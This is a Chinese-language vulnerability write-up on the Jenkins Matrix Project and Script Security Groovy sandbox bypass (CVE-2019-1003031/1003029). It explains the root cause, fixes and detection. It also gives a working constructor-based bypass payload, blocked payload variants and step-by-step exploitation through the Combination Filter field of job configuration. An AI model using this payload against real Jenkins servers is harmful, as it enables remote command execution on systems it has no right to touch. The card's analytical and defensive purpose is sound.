---
id: web-java-component-jenkins-matrix-project-combination-filter-groovy-sandbox-bypass
title: Jenkins Matrix Project Plugin <= 1.13 组合过滤器 Groovy 沙箱绕过（CVE-2019-1003031，配 Script Security <= 1.53 构造器类定义绕过 CVE-2019-1003029）：Job/Configure 在 Combination Filter 提交纯类定义脚本、构造器里执行命令即 RCE
type: scenario
domain: web
path: web/java/component
technique: jenkins-matrix-project-combination-filter-groovy-sandbox-constructor-bypass
tags:
- java
- jenkins
- groovy
- sandbox-bypass
- script-security
- matrix-project
- rce
- jenkins-plugin
cve:
- CVE-2019-1003031
- CVE-2019-1003029
affected_versions: Matrix Project Plugin <= 1.13；Script Security Plugin <= 1.53
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1314
  verified_at: '2026-12-15T23:53:15+08:00'
  notes: 已对照原文全文与11张图片（含GIF）核对：01 多配置项目入口、02 Combination Filter 帮助与 Filter 输入框、03/04 RejectedAccessException 栈（ProcessBuilder/new 与 Class.forName）、05/06 两个修复 commit 的 DoNotRunConstructor 测试、07 webpentest/Orange 评论、08 Demo、09-11 调试断点（FilterScript.parse:117、expression=combinationFilter、GroovyShell.parse）均与卡片一致；CVE-2019-1003031（Matrix Project <= 1.13，Job/Configure，修复1.14+）与 CVE-2019-1003029（Script Security <= 1.53，Overall/Read，修复1.54+，因CVE-2019-1003040建议1.56+）与原文一致，affected_versions 已按原文明确标注。dedup 其余候选仅 related（2018 Stapler 链、Script Console 等不同入口/CVE），非重复。无CTF名，domain=web 与 path 一致，无sources。未验证点：原文调试环境 Jenkins 版本号原文误写 1.150.3（截图 URL 为 2.150.3 推断，卡片已注明），本方未在 Jenkins 实机复现。已 verify。
url: /docs/web/java/component/web-java-component-jenkins-matrix-project-combination-filter-groovy-sandbox-bypass/
draft: false
kb_aliases:
- CVE-2019-1003031
- CVE-2019-1003029
- Jenkins Matrix Project 沙箱绕过
- Combination Filter Groovy RCE
- combinationFilter 参数
- DoNotRunConstructor
- Script Security 沙箱绕过
- 构造器类定义绕过
- SECURITY-1339
- SECURITY-1336
---

## 一句话结论

拥有 Job/Configure 权限的 Jenkins 用户可在 Multi-configuration project（Matrix Project，多配置项目）的 Configuration Matrix → Combination Filter 中填入只含一个类定义的 Groovy 脚本：保存配置（`POST /job/<job>/configSubmit`，参数 `combinationFilter`）时，`MatrixProject.submit → rebuildConfigurations → Combination.evalGroovyExpression → FilterScript.apply/evaluate → FilterScript.parse → GroovyShell.parse` 会解析该表达式，Groovy 在实例化该脚本类时直接执行其构造器代码，绕过 Script Security 沙箱对 `new ProcessBuilder`/`Class.forName` 等调用的白名单拦截，构造器中的 `"cmd".execute()` 即可在 Jenkins 控制器执行命令（Matrix Project Plugin <= 1.13 / CVE-2019-1003031；底层 Script Security Plugin <= 1.53 / CVE-2019-1003029）。修复：Matrix Project 1.14+，Script Security 1.54+（考虑 CVE-2019-1003040 建议 1.56+）。

## 原理

- **入口与求值链**：Matrix Project 插件提供“多配置项目”，Configuration Matrix 页勾选 Combination Filter 后会出现 Groovy 表达式输入框（用于稀疏化构建组合，见 img02 的帮助说明）。保存时 `POST /jenkins_2_150_3/job/cqq/configSubmit`，`combinationFilter` 参数即表达式；原文调试调用栈：
  `MatrixProject.submit:959` → `MatrixProject.rebuildConfigurations:658` → `Combination.evalGroovyExpression:91/101` → `FilterScript.apply:85` → `FilterScript.evaluate:45` → `FilterScript.parse:105/117` → `groovy.lang.GroovyShell#parse(String)`。
- **沙箱包装**：`FilterScript.parse` 用 `new GroovyShell(GroovySandbox.createSecureClassLoader(FilterScript.class.getClassLoader()), new Binding(), GroovySandbox...)`（SecureASTCustomizer/沙箱类加载器）并 `new FilterScript(shell.parse(expression))`，求值时由 Script Security 插件的 `GroovySandbox.run` 在沙箱拦截器下运行脚本。
- **常规 payload 被拦**（原文 img03/04 的异常栈）：
  - `(new java.lang.ProcessBuilder("/Applications/Calculator.app/Contents/MacOS/Calculator").start())==""` → `RejectedAccessException: Scripts not permitted to use new java.lang.ProcessBuilder`；
  - `"".getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec(...)` → `RejectedAccessException: Scripts not permitted to use staticMethod java.lang.Class forName`。
- **构造器类定义绕过**（webpentest 评论、Orange 回复）：Groovy 调用 `parseClass`/`GroovyShell.parse` 时会实例化以“类定义”为脚本体的类，不需要元编程（meta-programming）；把整个脚本写成只有一个类、把命令执行放在构造器里即可（webpentest 原话：script 必须只包含该 class 的定义，否则编译器会给 script 再包一层 class，内部类不会被实例化）。Orange 指出另一入口 `checkScript` 用的是 `GroovyShell.parse` 而非 `classLoader.parseClass`，所以无需元编程就能执行命令。原文作者实测 `public` 关键字不能使用，去掉后改用：
  ```groovy
  class poc{
  poc(){
  "/Applications/Calculator.app/Contents/MacOS/Calculator".execute()
  }
  }
  ```
  `String.execute()` 是 Groovy GDK 扩展（底层 Runtime.exec），构造器在解析/实例化阶段执行，未落入沙箱的白名单调用拦截路径。
- **修复线索**：script-security 修复 commit f2649a7（`@Issue("SECURITY-1336")` 测试 `blockConstructorInvocationAtRuntime`，用 `class DoNotRunConstructor { static void main(String[] args){} DoNotRunConstructor(){ jenkins.model.Jenkins.instance.createProject(...) } }` 断言不再成功）与 matrix-project 修复 commit 765fc39（`@Issue("SECURITY-1339")` 的 `testSandboxConstructors` 用同样类断言抛 `staticMethod jenkins.model.Jenkins getInstance`）——两处都引入 `DoNotRunConstructor`（不执行构造器）来封堵。
- **版本/权限**：CVE-2019-1003031 = Matrix Project Plugin <= 1.13（需 Job/Configure 权限，修复 1.14+）；CVE-2019-1003029 = Script Security Plugin <= 1.53（需 Overall/Read 权限，修复 1.54+，因 CVE-2019-1003040 需 1.56+）。原文调试环境：Jenkins 2.150.3（正文误写 1.150.3，截图 URL 为 jenkins_2_150_3）、Matrix Project Plugin 1.13、Script Security Plugin 1.53。

## 触发条件

- Jenkins 安装 Matrix Project Plugin <= 1.13，且脚本沙箱依赖的 Script Security Plugin <= 1.53（原文环境 Jenkins 2.150.3 + 两插件 1.13/1.53）。
- 攻击者具有 Job/Configure 权限（能新建/编辑多配置项目并提交 `combinationFilter`）；仅走 CVE-2019-1003029 的其它沙箱入口时需 Overall/Read 权限。
- 目标允许 Jenkins 进程执行系统命令（未另行沙箱化/容器隔离受限）。
- 脚本正文必须是“仅包含类定义”的形态，构造器里的命令才会在解析实例化时执行；`public` 修饰符在该上下文不可用。

## 利用步骤

1. 以 Job/Configure 权限登录 Jenkins，新建任务选择“构建一个多配置项目”（img01）或编辑已有 Matrix Job。
2. 进入 Configuration Matrix 页勾选 Combination Filter，在 Filter 输入框填入纯类定义 payload（img02 输入框；原文调试中变量 `expression` 即该字符串）：
   ```groovy
   class poc{
   poc(){
   "/Applications/Calculator.app/Contents/MacOS/Calculator".execute()
   }
   }
   ```
3. 点击 Save/Apply，确认提交了 `POST /jenkins_2_150_3/job/cqq/configSubmit` 且表单参数 `combinationFilter` 为上述 payload（img09/10 调试截图）。
4. 服务端执行到 `FilterScript.parse` 的 `new FilterScript(shell.parse(expression))`（img11）时解析表达式、实例化 `poc` 类并执行其构造器中的 `.execute()` → 启动 Calculator（Demo gif img08 末尾可见 Calculator 弹出），实战把路径换成 `bash -c '...'` 或 `curl` 等即控制器 RCE。
5. 若提交后报 `RejectedAccessException`（如 img03/04），说明 payload 未走构造器绕过路径——检查脚本体是否混入其他语句、是否加了 `public`、类名与语法是否正确。

## PoC

被沙箱拒绝的常规尝试（可作为缺陷验证/检测信号）：

```groovy
(new java.lang.ProcessBuilder("/Applications/Calculator.app/Contents/MacOS/Calculator").start())==""
```

```groovy
("".getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("/Applications/Calculator.app/Contents/MacOS/Calculator"))==""
```

绕过 payload（填入 Configuration Matrix → Combination Filter；原文实测版）：

```groovy
class poc{
poc(){
"/Applications/Calculator.app/Contents/MacOS/Calculator".execute()
}
}
```

评论原版 PoC 形态（注意原文实际使用时去掉 `public`）：

```groovy
public class Tst {
public Tst()
"your cmd here".execute()
}
}
```

触发请求面：`POST /jenkins_2_150_3/job/cqq/configSubmit`，参数 `combinationFilter=<上述 Groovy>`。

## 变体与关联

- **同源 CVE 拆分**：CVE-2019-1003029（Script Security <= 1.53，SECURITY-1336，需 Overall/Read）是构造器类定义绕过的通用条目；CVE-2019-1003031（Matrix Project <= 1.13，SECURITY-1339，需 Job/Configure）是其在 Matrix 组合过滤器 `FilterScript` 求值链上的具体门面；同一 payload 对二者通用。
- **与既有 2018 卡的区别**：[[web-java-component-jenkins-cve-2018-1000861-stapler-route-acl-groovy-sandbox-bypass]] 是未授权 Stapler 路由 ACL 绕过直达 `SecureGroovyScript/checkScript` 的 2018 链（编译期 @ASTTest/@Grab 或类构造器）；本卡是 2019 认证后的 Matrix Project 组合过滤器入口，CVEs、权限要求与求值链均不同。
- **关联**：[[web-java-component-jenkins-unauth-manage-script-console-rce]]、[[web-java-component-jenkins-remotingdiagnostics-agent-groovy-spray]]（Jenkins Groovy 执行相关其它入口）；Orange 的 meta-programming 未授权 RCE 分析与 CVE-2018-1000861 分析为原文引用背景。
- **变体**：命令可换数组形式 `['bash','-c','...'].execute()` 或配合 `execute().waitFor()`；类名/构造器名可换（须一致）；不同 Jenkins 版本/插件对 `public` 及脚本包装行为略有差异。
- **边界**：Matrix Project 1.14+、Script Security 1.54+（建议 1.56+）后失效；需 Job/Configure；脚本必须“仅类定义”；沙箱白名单启用时直接 new/反射仍被拒。

## 检测与防御

- **防御**：升级 Matrix Project Plugin ≥ 1.14、Script Security Plugin ≥ 1.56（至少 1.54 修复 CVE-2019-1003029，考虑 CVE-2019-1003040 需 1.56+）；最小权限，收紧 Job/Configure 与非管理员对 Job 配置的权限；使用 Script Security 脚本审批（Groovy 需管理员审批）；避免在不必要的 Job 使用 Combination Filter 等 Groovy 求值特性；控制器与构建节点隔离。
- **检测**：审计 configSubmit 请求中 `combinationFilter` 含类定义/构造器/`.execute()`/`Runtime`/`ProcessBuilder`；搜索 Jenkins 配置与日志中的 `combinationFilter`、`GroovyShell.parse`、`DoNotRunConstructor` 相关报错；监控 Jenkins 进程派生异常子进程（Calculator/bash/sh/curl/nc）与来自 `FilterScript` 的 `RejectedAccessException`（`Scripts not permitted to use ...`）；核对插件版本 Matrix Project <= 1.13、Script Security <= 1.53 指纹。
